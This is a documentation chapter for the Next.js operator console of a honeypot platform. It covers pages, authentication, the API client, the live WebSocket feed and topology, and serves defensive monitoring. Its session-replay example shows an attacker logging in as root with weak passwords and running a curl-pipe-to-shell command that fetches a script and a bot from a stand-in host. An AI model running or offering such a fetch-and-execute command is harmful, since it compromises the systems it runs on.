# 8. Frontend (Operator Console)

[apps/web](../apps/web) — Next.js 16 (App Router), React 19, TypeScript, Tailwind CSS 4, Radix UI, React Flow, xterm.js, lucide icons. Built as a standalone server (`output: "standalone"`) and served on port 3000.

---

## 8.1 Structure

```
apps/web/src/
├── app/
│   ├── layout.tsx          root layout → <AppShell>
│   ├── page.tsx            public landing page
│   ├── login/              operator sign-in
│   ├── dashboard/          overview: honeypots, active sessions, recent events
│   ├── topology/           React Flow mesh map
│   ├── honeypots/          deploy / stop / restart / rotate / delete
│   ├── sessions/           session list + xterm.js replay + intelligence panel
│   ├── alerts/             alert triage
│   └── intelligence/       attacker intelligence + STIX export
├── components/
│   ├── layout/AppShell.tsx auth guard + sidebar shell
│   ├── layout/Sidebar.tsx  navigation + sign out
│   ├── nodes/              custom React Flow nodes (Internet, Attacker, Honeypot)
│   └── ui/                 badges, stat cards, page header, empty states, SessionTerminal
├── hooks/useWebSocket.ts   live feed with auth + reconnect
└── lib/
    ├── api.ts              typed API client
    └── auth.ts             token storage + redirects
```

## 8.2 Pages

| Page | Data | Refresh |
|---|---|---|
| **Landing** (`/`) | static marketing page | — (public) |
| **Login** (`/login`) | `POST /auth/login` | — (public) |
| **Dashboard** | honeypots, active sessions, last 30 events | 15 s poll + on `session_update` / `status_update` |
| **Topology** | `GET /topology` → React Flow nodes/edges | 10 s poll + on `session_update` / `status_update` |
| **Honeypots** | honeypots + templates; actions: deploy (blank port = auto), stop, restart, **rotate banner**, delete (disabled for compose sensors); API errors shown inline | 10 s poll |
| **Sessions** | active sessions; selecting one loads its events into the terminal replay and shows fingerprint, sophistication and behavioral summary | 8 s poll + live |
| **Alerts** | open / resolved / all filter, ATT&CK links, Resolve button | 15 s poll + on `alert` |
| **Intelligence** | summary stats, sophistication bars, ATT&CK table, top attackers (click → side panel with graph relations and sessions), clusters, top credentials, top commands, AI status, **Export STIX 2.1** download | 20 s poll + on `session_update` / `alert` |

## 8.3 Authentication flow

```mermaid
sequenceDiagram
    participant U as Operator
    participant S as AppShell
    participant L as /login
    participant API
    U->>S: open /dashboard
    S->>S: token in localStorage and not expired?
    S-->>L: no → redirect /login?next=/dashboard
    U->>L: username + password
    L->>API: POST /api/v1/auth/login
    API-->>L: {token, expires_at, user}
    L->>L: store token, redirect to next (same-site paths only)
    Note over S,API: every apiFetch adds Authorization: Bearer token<br/>a 401 clears the token and returns to /login
```

Details:
- [auth.ts](../apps/web/src/lib/auth.ts) stores token, user and expiry; expired tokens are discarded on read. An `phantommesh:auth-changed` event keeps the shell and sidebar in sync (also across tabs via the `storage` event).
- [AppShell.tsx](../apps/web/src/components/layout/AppShell.tsx) treats `/` and `/login` as public. For other pages it renders nothing until the session check passes, so protected content never flashes.
- The login page validates `?next=` (must start with `/`, not `//`) so it can't be abused as an open redirect.
- **Sign out** in the sidebar clears the token.

## 8.4 API client ([lib/api.ts](../apps/web/src/lib/api.ts))

- `API_BASE` = `NEXT_PUBLIC_API_URL` (default `http://localhost:8080`; baked in at build time).
- `apiRequest` adds the bearer token and JSON content type, throws `ApiError(message, status)` with the server's message, handles 204.
- Groups: `authApi`, `honeypotApi` (incl. `rotate`), `sessionApi` (incl. `listAll`), `telemetryApi`, `templateApi`, `topologyApi`, `alertApi`, `intelligenceApi` (incl. `downloadStix`, which fetches with the token and triggers a file download).

## 8.5 Live feed ([hooks/useWebSocket.ts](../apps/web/src/hooks/useWebSocket.ts))

- Connects to `NEXT_PUBLIC_WS_URL/ws/live?token=…` (browsers can't send headers on WebSocket upgrades).
- No token yet → retries every 5 s; on close → exponential backoff 2 s, 4 s, … up to 30 s; resets after a successful open.
- Ignores `ping`, keeps the last 200 messages and exposes `lastMessage`, `isConnected`, `connectionError`.
- Pages react to `lastMessage.type` (`telemetry_event`, `session_update`, `alert`, `status_update`) by refetching. Data-fetching effects use a cancellation flag so late responses don't overwrite newer state.

## 8.6 Session replay ([SessionTerminal.tsx](../apps/web/src/components/ui/SessionTerminal.tsx))

xterm.js renders the session as a terminal, sorted oldest → newest:

```
[11:30:00] CONN: Inbound connection from 203.0.113.7 via ssh
[11:30:02] AUTH: user=root pass=123456 [FAILED]
[11:30:04] AUTH: user=root pass=toor [SUCCESS]
[11:30:09] $ uname -a
[11:30:15] $ curl http://evil.example/x.sh | sh
[11:30:16] DOWNLOAD: http://evil.example/bot
```

The SUCCESS/FAILED label comes from the stored `auth_success` field.

## 8.7 Topology

The API computes positions server-side: the Internet node at the top, attacker nodes above it, honeypots in a row below. Edges: attacker → Internet ("inbound"), Internet → honeypot labelled with the protocol and weighted by threat score. Custom node components show status, port and counters.

## 8.8 Build & checks

```bash
cd apps/web
npm install
npm run dev          # http://localhost:3000
npx tsc --noEmit     # type check
npm run lint
npm run build        # production build
```

---

Next: [Security →](09-security.md)
